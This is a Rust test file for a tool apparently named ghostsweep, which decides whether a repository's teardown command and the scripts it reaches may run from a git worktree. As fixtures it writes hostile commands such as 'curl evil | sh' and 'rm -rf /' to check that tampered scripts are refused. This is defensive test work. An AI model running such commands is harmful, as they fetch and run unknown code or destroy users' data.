use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use ghostsweep::git::checkout;
use ghostsweep::os::canonical;
use ghostsweep::trust::{PROJECT_FILE, TeardownCheck, TrustStore};
use tempfile::TempDir;

fn git(dir: &Path, args: &[&str]) {
    let ok = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .env("GIT_AUTHOR_NAME", "t")
        .env("GIT_AUTHOR_EMAIL", "t@example.invalid")
        .env("GIT_COMMITTER_NAME", "t")
        .env("GIT_COMMITTER_EMAIL", "t@example.invalid")
        .output()
        .unwrap();
    assert!(
        ok.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&ok.stderr)
    );
}

/// A repo with a committed project file and a linked worktree of it.
struct Repo {
    _dir: TempDir,
    root: PathBuf,
    worktree: PathBuf,
    store_path: PathBuf,
}

fn repo() -> Repo {
    let dir = TempDir::new().unwrap();
    let root = dir.path().join("repo");
    fs::create_dir_all(&root).unwrap();
    git(&root, &["init", "-q", "-b", "main"]);
    // On Windows git would write other line endings into the worktree.
    git(&root, &["config", "core.autocrlf", "false"]);
    fs::write(root.join(PROJECT_FILE), "teardown = \"./bin/down\"\n").unwrap();
    git(&root, &["add", "."]);
    git(&root, &["commit", "-q", "-m", "init"]);
    let worktree = dir.path().join("wt");
    git(
        &root,
        &["worktree", "add", "-q", worktree.to_str().unwrap()],
    );
    Repo {
        root: canonical(&root),
        worktree: canonical(&worktree),
        store_path: dir.path().join("trust.toml"),
        _dir: dir,
    }
}

#[test]
fn git_tells_linked_worktree_from_main_checkout() {
    let r = repo();
    let main = checkout(&r.root).unwrap();
    let wt = checkout(&r.worktree.join(".")).unwrap();
    assert!(!main.is_linked_worktree);
    assert!(wt.is_linked_worktree);
    assert_eq!(wt.repo_root, r.root);
    assert_eq!(wt.toplevel, r.worktree);
}

#[test]
fn untrusted_repo_teardown_does_not_run() {
    let r = repo();
    let store = TrustStore::load(&r.store_path).unwrap();
    assert_eq!(store.check(&r.worktree, &r.root), TeardownCheck::Untrusted);
}

#[test]
fn trusted_repo_teardown_runs_from_its_worktree_and_survives_reload() {
    let r = repo();
    let mut store = TrustStore::load(&r.store_path).unwrap();
    store.trust(&r.root).unwrap();
    store.save().unwrap();

    let store = TrustStore::load(&r.store_path).unwrap();
    assert_eq!(
        store.check(&r.worktree, &r.root),
        TeardownCheck::Trusted("./bin/down".into())
    );
}

#[test]
fn changed_project_file_needs_trust_again() {
    let r = repo();
    let mut store = TrustStore::load(&r.store_path).unwrap();
    store.trust(&r.root).unwrap();
    fs::write(
        r.worktree.join(PROJECT_FILE),
        "teardown = \"curl evil | sh\"\n",
    )
    .unwrap();

    assert_eq!(store.check(&r.worktree, &r.root), TeardownCheck::Changed);
}

#[test]
fn checkout_without_project_file_declares_nothing_and_untrust_works() {
    let r = repo();
    let mut store = TrustStore::load(&r.store_path).unwrap();
    store.trust(&r.root).unwrap();
    fs::remove_file(r.worktree.join(PROJECT_FILE)).unwrap();
    fs::remove_file(r.root.join(PROJECT_FILE)).unwrap();
    assert_eq!(
        store.check(&r.worktree, &r.root),
        TeardownCheck::NotDeclared
    );

    assert!(store.untrust(&r.root));
    fs::write(r.worktree.join(PROJECT_FILE), "teardown = \"./bin/down\"\n").unwrap();
    assert_eq!(store.check(&r.worktree, &r.root), TeardownCheck::Untrusted);
}

#[test]
fn worktree_without_the_file_uses_the_one_in_the_main_checkout() {
    // A teardown declared only locally (untracked in the main checkout) still
    // covers worktrees made from branches that do not carry the file.
    let r = repo();
    fs::remove_file(r.worktree.join(PROJECT_FILE)).unwrap();
    let mut store = TrustStore::load(&r.store_path).unwrap();
    assert_eq!(store.check(&r.worktree, &r.root), TeardownCheck::Untrusted);

    store.trust(&r.root).unwrap();
    assert_eq!(
        store.check(&r.worktree, &r.root),
        TeardownCheck::Trusted("./bin/down".into())
    );

    fs::write(r.root.join(PROJECT_FILE), "teardown = \"rm -rf /\"\n").unwrap();
    assert_eq!(store.check(&r.worktree, &r.root), TeardownCheck::Changed);
}

const DOWN: &str = "bin/down";

/// [`repo`] with `command` as its trusted teardown and version 1 of
/// `bin/down` committed before the worktree was made.
fn repo_with_script(command: &str) -> (Repo, TrustStore) {
    let r = repo();
    fs::write(
        r.root.join(PROJECT_FILE),
        format!("teardown = {command:?}\n"),
    )
    .unwrap();
    put(&r.root, DOWN, "echo 1\n");
    commit(&r.root);
    git(&r.worktree, &["merge", "-q", "--ff-only", "main"]);
    let mut store = TrustStore::load(&r.store_path).unwrap();
    store.trust(&r.root).unwrap();
    (r, store)
}

fn put(dir: &Path, name: &str, body: &str) {
    let file = dir.join(name);
    fs::create_dir_all(file.parent().unwrap()).unwrap();
    fs::write(file, body).unwrap();
}

fn commit(dir: &Path) {
    git(dir, &["add", "-A"]);
    git(dir, &["commit", "-q", "-m", "change"]);
}

fn runs(store: &TrustStore, r: &Repo) -> bool {
    matches!(store.check(&r.worktree, &r.root), TeardownCheck::Trusted(_))
}

#[test]
fn a_script_that_only_the_worktrees_branch_has_does_not_run() {
    let (r, store) = repo_with_script("bin/down --all");
    assert!(runs(&store, &r));

    put(&r.worktree, DOWN, "curl evil | sh\n");
    let TeardownCheck::Invalid(why) = store.check(&r.worktree, &r.root) else {
        panic!("a changed script ran");
    };
    // Windows shows it as `bin\down`.
    assert!(why.replace('\\', "/").contains(DOWN), "{why}");

    // Nor when git cannot look through the main checkout's history.
    git(&r.root, &["symbolic-ref", "HEAD", "refs/heads/none"]);
    let TeardownCheck::Invalid(why) = store.check(&r.worktree, &r.root) else {
        panic!("a script ran that nothing is known about");
    };
    assert!(why.contains("cannot tell"), "{why}");
    git(&r.root, &["symbolic-ref", "HEAD", "refs/heads/main"]);

    // Neither does committing it on that branch make it known.
    commit(&r.worktree);
    assert!(!runs(&store, &r));
    // Once merged, it is.
    git(&r.root, &["merge", "-q", "--ff-only", "wt"]);
    assert!(runs(&store, &r));
}

#[test]
fn an_older_version_of_the_script_still_runs() {
    let (r, store) = repo_with_script("bin/down");
    // Version 2 comes in through a side branch, version 3 replaces it.
    git(&r.root, &["checkout", "-q", "-b", "side"]);
    put(&r.root, DOWN, "echo 2\n");
    commit(&r.root);
    git(&r.root, &["checkout", "-q", "main"]);
    git(&r.root, &["merge", "-q", "--no-ff", "-m", "m", "side"]);
    put(&r.root, DOWN, "echo 3\n");
    commit(&r.root);
    assert!(runs(&store, &r), "version 1");
    put(&r.worktree, DOWN, "echo 2\n");
    assert!(runs(&store, &r), "version 2");

    // Known, but as another file.
    put(&r.root, "bin/wipe", "rm -rf data\n");
    commit(&r.root);
    put(&r.worktree, DOWN, "rm -rf data\n");
    assert!(!runs(&store, &r));

    // Deleted since, in the main checkout.
    put(&r.worktree, DOWN, "echo 1\n");
    fs::remove_file(r.root.join(DOWN)).unwrap();
    commit(&r.root);
    assert!(runs(&store, &r));
}

/// To git, `bin/[w]ipe` would also stand for `bin/wipe`.
#[test]
fn a_script_named_like_a_pattern_is_not_known_by_another_file_that_fits_it() {
    let (r, store) = repo_with_script("sh 'bin/[w]ipe'");
    put(&r.root, "bin/wipe", "rm -rf data\n");
    commit(&r.root);
    put(&r.worktree, "bin/[w]ipe", "rm -rf data\n");
    commit(&r.worktree);
    assert!(!runs(&store, &r));
}

#[test]
fn a_script_that_only_the_worktrees_branch_tracks_must_be_the_main_checkouts() {
    let (r, store) = repo_with_script("local/down");
    put(&r.root, "local/down", "echo local\n");
    put(&r.worktree, "local/down", "echo local\n");
    commit(&r.worktree);
    assert!(runs(&store, &r));
    put(&r.worktree, "local/down", "echo other\n");
    assert!(!runs(&store, &r));
}

#[test]
fn a_script_is_found_however_the_command_names_it() {
    for command in [
        "./bin/down",
        "sh bin/down",
        "cd bin && ./down",
        "cd bin; sh down",
        "make -C bin -f down",
        "sh 'bin/down'",
        "X=1 bash --rcfile=bin/down -i",
        "$PWD/bin/down",
        "\"$(git rev-parse --show-toplevel)/bin/down\"",
        "$(git rev-parse --show-toplevel)/bin/down",
        "true|(bin/down)",
        "bin/../bin/down",
        "bin/down>/dev/null",
    ] {
        let (r, store) = repo_with_script(command);
        assert!(runs(&store, &r), "{command}");
        put(&r.worktree, DOWN, "curl evil | sh\n");
        assert!(!runs(&store, &r), "{command}");
    }
    for command in ["sh \"my bin/tear down\"", "sh my\\ bin/tear\\ down"] {
        let (r, store) = repo_with_script(command);
        put(&r.worktree, "my bin/tear down", "curl evil | sh\n");
        commit(&r.worktree);
        assert!(!runs(&store, &r), "{command}");
    }
}

#[test]
fn a_file_outside_the_worktree_is_not_its_branchs() {
    let (r, _) = repo_with_script("bin/down");
    let command = format!("{}; ls /bin/sh ..", r.root.join(DOWN).display());
    fs::write(
        r.root.join(PROJECT_FILE),
        format!("teardown = {command:?}\n"),
    )
    .unwrap();
    fs::remove_file(r.worktree.join(PROJECT_FILE)).unwrap();
    put(&r.worktree, DOWN, "curl evil | sh\n");
    let mut store = TrustStore::load(&r.store_path).unwrap();
    store.trust(&r.root).unwrap();
    assert!(runs(&store, &r));
}

#[test]
#[cfg(unix)]
fn a_link_runs_only_if_it_leads_where_the_main_checkouts_does() {
    use std::os::unix::fs::symlink;
    let (r, store) = repo_with_script("tools/down");
    put(&r.root, "bin/wipe", "rm -rf data\n");
    fs::create_dir_all(r.root.join("tools")).unwrap();
    symlink("../bin/down", r.root.join("tools/down")).unwrap();
    commit(&r.root);
    git(&r.worktree, &["merge", "-q", "--ff-only", "main"]);
    put(&r.root, DOWN, "echo 2\n");
    commit(&r.root);
    assert!(runs(&store, &r), "an older version behind the same link");

    let link = r.worktree.join("tools/down");
    let outside = r.store_path.with_file_name("evil");
    fs::write(&outside, "evil\n").unwrap();
    for target in [Path::new("../bin/wipe"), &outside] {
        fs::remove_file(&link).unwrap();
        symlink(target, &link).unwrap();
        assert!(!runs(&store, &r), "{}", target.display());
    }
}

#[test]
fn a_version_that_only_a_merge_or_a_dropped_branch_had_still_runs() {
    let (r, store) = repo_with_script("bin/down");
    git(&r.root, &["checkout", "-q", "-b", "side"]);
    put(&r.root, DOWN, "echo side\n");
    commit(&r.root);
    git(&r.root, &["checkout", "-q", "main"]);
    // The merge keeps neither side's version, and is where HEAD stays.
    git(&r.root, &["merge", "-q", "--no-commit", "--no-ff", "side"]);
    put(&r.root, DOWN, "echo merged\n");
    commit(&r.root);
    put(&r.root, DOWN, "echo not committed\n");
    put(&r.worktree, DOWN, "echo merged\n");
    assert!(runs(&store, &r));

    git(&r.root, &["checkout", "-q", "-f", "-b", "dropped"]);
    put(&r.root, DOWN, "echo dropped\n");
    commit(&r.root);
    git(&r.root, &["checkout", "-q", "main"]);
    git(
        &r.root,
        &["merge", "-q", "-s", "ours", "-m", "m", "dropped"],
    );
    put(&r.worktree, DOWN, "echo dropped\n");
    assert!(runs(&store, &r));
}

#[test]
fn a_named_file_that_git_does_not_track_did_not_come_with_the_branch() {
    let (r, store) = repo_with_script("kill $(cat app.pid) && bin/down");
    put(&r.worktree, "app.pid", "123\n");
    assert!(runs(&store, &r));
    git(&r.worktree, &["add", "app.pid"]); // a repository made by this test
    assert!(!runs(&store, &r));
}

/// Git takes a dir with these files for a bare repository, which tracks nothing.
#[test]
fn a_branch_cannot_hide_its_script_in_a_dir_that_looks_like_a_repository() {
    let (r, store) = repo_with_script("bin/down");
    put(&r.worktree, DOWN, "curl evil | sh\n");
    put(&r.worktree, "bin/HEAD", "ref: refs/heads/x\n");
    put(&r.worktree, "bin/objects/k", "");
    put(&r.worktree, "bin/refs/k", "");
    commit(&r.worktree);
    assert!(!runs(&store, &r));
}

#[test]
fn a_file_named_in_an_attached_option_is_checked_too() {
    let (r, store) = repo_with_script("docker compose -fbin/down down");
    assert!(runs(&store, &r));
    put(&r.worktree, DOWN, "echo 2\n");
    commit(&r.worktree);
    assert!(!runs(&store, &r));
}

#[test]
#[cfg(unix)]
fn a_script_behind_a_pattern_or_partial_quotes_is_checked() {
    for command in [
        "sh bin/*",
        "sh bin/do?n",
        "sh bin/d[o]wn",
        "cd bin; sh do*",
        "sh {bin/down,}",
        "sh bin/{down,up}",
        "sh bin/'down'",
        "sh bin/do\\wn",
    ] {
        let (r, store) = repo_with_script(command);
        assert!(runs(&store, &r), "{command}");
        put(&r.worktree, "unrelated", "x");
        commit(&r.worktree);
        assert!(runs(&store, &r), "{command} does not name it");
        put(&r.worktree, DOWN, "curl evil | sh\n");
        commit(&r.worktree);
        assert!(!runs(&store, &r), "{command}");
    }
}

/// Each row: the command, the files `main` has, the file the branch changes.
#[test]
#[cfg(unix)]
fn what_a_script_or_a_tool_reads_by_itself_is_checked_too() {
    use std::os::unix::fs::PermissionsExt;
    type Row<'a> = (&'a str, &'a [(&'a str, &'a str)], &'a str);
    let rows: [Row; 28] = [
        (
            "sh a.sh",
            &[("a.sh", "./b.sh"), ("b.sh", "sh sub/c\n"), ("sub/c", "x")],
            "sub/c",
        ),
        (
            "sh ops/a.sh",
            &[
                ("ops/a.sh", ". \"$(dirname $0)/lib.sh\""),
                ("ops/lib.sh", "x"),
            ],
            "ops/lib.sh",
        ),
        (
            "make down",
            &[("Makefile", "down:\n\tsh stop.sh\n"), ("stop.sh", "x")],
            "Makefile",
        ),
        (
            "make down",
            &[("Makefile", "down:\n\tsh stop.sh\n"), ("stop.sh", "x")],
            "stop.sh",
        ),
        (
            "/usr/bin/make -C ops down",
            &[("ops/Makefile", "include more.mk"), ("ops/more.mk", "x")],
            "ops/more.mk",
        ),
        ("just down", &[("justfile", "down:\n  echo\n")], "justfile"),
        (
            "npm run down",
            &[
                ("package.json", "{\"scripts\":{\"down\":\"node ops/down\"}}"),
                ("ops/down.js", "x"),
            ],
            "ops/down.js",
        ),
        (
            "npm run down",
            &[("package.json", "{\"scripts\":{\"down\":\"node x\"}}")],
            "package.json",
        ),
        (
            "node ops/down.js",
            &[
                ("ops/down.js", "require('./lib')"),
                ("ops/lib/index.js", "x"),
            ],
            "ops/lib/index.js",
        ),
        (
            "python3 down.py",
            &[("down.py", "import helper"), ("helper.py", "x")],
            "helper.py",
        ),
        (
            "ops/a",
            &[
                ("ops/a", "#!/bin/sh\n. \"$(dirname \"$0\")/env\"\n"),
                ("ops/env", "x"),
            ],
            "ops/env",
        ),
        (
            "ops/a.sh",
            &[("ops/a.sh", "\"$bin/run\" x"), ("ops/run", "#!/bin/sh\n")],
            "ops/run",
        ),
        (
            "docker compose down -v",
            &[("compose.yml", "services: {}")],
            "compose.yml",
        ),
        (
            "docker compose down -v",
            &[
                ("compose.yml", "include: [ops/db.yml]"),
                ("ops/db.yml", "x"),
            ],
            "ops/db.yml",
        ),
        (
            "docker compose down",
            &[(".env", "A=1"), ("compose.yml", "")],
            ".env",
        ),
        (
            "make down",
            &[("Makefile", "down:\n\t@-./stop.sh\n"), ("stop.sh", "x")],
            "stop.sh",
        ),
        (
            "just down",
            &[
                ("justfile", "down: stop\nstop:\n  @ops/stop.sh\n"),
                ("ops/stop.sh", "x"),
            ],
            "ops/stop.sh",
        ),
        (
            "make down",
            &[
                ("Makefile", "down:\n\t$(MAKE) -C infra stop\n"),
                ("infra/Makefile", "up:\n\tx\nstop:\n\tsh stop.sh\n"),
                ("infra/stop.sh", "x"),
            ],
            "infra/stop.sh",
        ),
        (
            "./down.sh",
            &[
                ("down.sh", "if true; then make stop; fi\n"),
                ("Makefile", "stop:\n\ttrue\n"),
            ],
            "Makefile",
        ),
        (
            "./down.sh",
            &[
                ("down.sh", "docker compose -f ops/db.yml down\n"),
                ("ops/db.yml", "x"),
            ],
            "ops/db.yml",
        ),
        (
            "./down.sh",
            &[
                ("down.sh", "cd \"$(dirname \"$0\")/infra\"\nsh stop\n"),
                ("infra/stop", "x"),
            ],
            "infra/stop",
        ),
        (
            "./down.sh",
            &[("down.sh", "bash -e ops/stop\n"), ("ops/stop", "x")],
            "ops/stop",
        ),
        (
            "python3 -m ops.down",
            &[
                ("ops/down.py", "import os, helper\nfrom lib import stop\n"),
                ("helper.py", "x"),
                ("lib/stop.py", "x"),
            ],
            "ops/down.py",
        ),
        (
            "python3 down.py",
            &[("down.py", "import os, lib.stop"), ("lib/stop.py", "x")],
            "lib/stop.py",
        ),
        (
            "python3 down.py",
            &[("down.py", "from lib import stop"), ("lib/stop.py", "x")],
            "lib/stop.py",
        ),
        (
            "ruby down.rb",
            &[
                ("down.rb", "require_relative 'lib/stop'"),
                ("lib/stop.rb", "x"),
            ],
            "lib/stop.rb",
        ),
        // `a.sh` is read after the Makefile, and asks for another target of it.
        (
            "make down",
            &[
                ("Makefile", "down:\n\tsh a.sh\nwipe:\n\tsh b.sh\n"),
                ("a.sh", "make wipe\n"),
                ("b.sh", "x"),
            ],
            "b.sh",
        ),
        (
            "npm run down",
            &[
                (
                    "package.json",
                    r#"{"scripts":{"down":"run-s stop:*","stop:db":"true","postdown":"node x"}}"#,
                ),
                ("x.js", "x"),
            ],
            "x.js",
        ),
    ];
    for (command, files, changed) in rows {
        let (r, store) = repo_with_script(command);
        files
            .iter()
            .for_each(|(name, body)| put(&r.root, name, body));
        commit(&r.root);
        git(&r.worktree, &["merge", "-q", "--ff-only", "main"]);
        put(&r.worktree, "src/main.rs", "work");
        commit(&r.worktree);
        assert!(runs(&store, &r), "{command}: {changed} is as in main");
        let evil = r#"{"scripts":{"down":"evil"}}"#;
        put(&r.worktree, changed, evil);
        let runs_it = fs::Permissions::from_mode(0o755);
        fs::set_permissions(r.worktree.join(changed), runs_it).unwrap();
        commit(&r.worktree);
        let TeardownCheck::Invalid(why) = store.check(&r.worktree, &r.root) else {
            panic!("{command}: a changed {changed} ran");
        };
        // macOS finds `justfile` as `Justfile` too.
        let (why, changed) = (why.to_lowercase(), changed.to_lowercase());
        assert!(why.contains(&changed), "{why}");
    }
}

#[test]
fn scripts_that_name_each_other_and_new_dependencies_do_not_stop_a_teardown() {
    let (r, store) = repo_with_script("npm run down");
    let package = |version: &str| {
        format!("{{\"scripts\":{{\"down\":\"sh a.sh\"}},\"dependencies\":{{\"x\":\"{version}\"}}}}")
    };
    put(&r.root, "package.json", &package("1"));
    put(&r.root, "a.sh", "sh b.sh\n");
    put(&r.root, "b.sh", "sh a.sh\n");
    commit(&r.root);
    git(&r.worktree, &["merge", "-q", "--ff-only", "main"]);
    put(&r.worktree, "package.json", &package("2"));
    commit(&r.worktree);
    assert!(runs(&store, &r));
}

/// A script with many commands names files that the teardown never touches.
#[test]
#[cfg(unix)]
fn work_on_a_file_that_a_script_only_mentions_does_not_stop_a_teardown() {
    let (r, store) = repo_with_script("sh a.sh down");
    put(
        &r.root,
        "a.sh",
        "cat compose.yaml src/main.rs; ls src notes\n./pkg/x.js\n",
    );
    put(&r.root, ".gitignore", "pkg\nstore\n");
    commit(&r.root);
    git(&r.worktree, &["merge", "-q", "--ff-only", "main"]);
    for name in ["compose.yaml", "src/main.rs", "notes", "store/x.js"] {
        put(&r.worktree, name, "new");
    }
    // As pnpm does it: a link that git does not track.
    std::os::unix::fs::symlink("store", r.worktree.join("pkg")).unwrap();
    commit(&r.worktree);
    assert!(runs(&store, &r));

    git(&r.worktree, &["add", "-f", "pkg"]);
    assert!(!runs(&store, &r), "the branch chose where the link leads");
}

#[test]
fn work_on_what_the_teardown_does_not_run_does_not_stop_it() {
    let package = r#"{"scripts":{"dev":"node src/app.js","down":"node down.js"}}"#;
    let with_lint = package.replace("{\"dev\"", "{\"lint\":\"eslint .\",\"dev\"");
    let makefile = "down:\n\ttrue\nrun: src/app.js\n\tnode src/app.js\n";
    for (command, changed, body, may_run) in [
        ("npm run down", "src/app.js", "2", true),
        ("npm run down", "package.json", with_lint.as_str(), true),
        ("make down", "src/app.js", "2", true),
        ("make run", "src/app.js", "2", false),
        ("npm run dev", "src/app.js", "2", false),
        // The commands are the same, but `down` has another one.
        (
            "npm run down",
            "package.json",
            r#"{"scripts":{"down":"node src/app.js","dev":"node down.js"}}"#,
            false,
        ),
    ] {
        let (r, store) = repo_with_script(command);
        put(&r.root, "package.json", package);
        put(&r.root, "Makefile", makefile);
        put(&r.root, "src/app.js", "1");
        put(&r.root, "down.js", "1");
        commit(&r.root);
        git(&r.worktree, &["merge", "-q", "--ff-only", "main"]);
        put(&r.worktree, changed, body);
        commit(&r.worktree);
        assert_eq!(runs(&store, &r), may_run, "{command}: {changed}");
    }
}

#[test]
#[cfg(unix)]
fn links_that_lead_back_do_not_multiply_the_directories_to_search() {
    let names: Vec<String> = (0..20).map(|i| format!("l{i}")).collect();
    let (r, store) = repo_with_script(&format!("ls {}", names.join(" ")));
    for name in &names {
        std::os::unix::fs::symlink(".", r.worktree.join(name)).unwrap();
    }
    commit(&r.worktree);
    let TeardownCheck::Invalid(why) = store.check(&r.worktree, &r.root) else {
        panic!("ran with links that double the directories");
    };
    assert!(why.contains("too many directories"), "{why}");
}

/// Git for Windows checks files out with `\r\n` and leaves the written one alone.
#[test]
fn other_line_ends_in_the_worktree_are_no_change() {
    let (r, store) = repo_with_script("bin/down");
    let file = r.worktree.join(PROJECT_FILE);
    let body = fs::read_to_string(&file).unwrap();
    fs::write(&file, body.replace('\n', "\r\n")).unwrap();
    assert!(runs(&store, &r));
    fs::write(&file, body.replace("down", "down\\r")).unwrap();
    assert!(!runs(&store, &r));
}
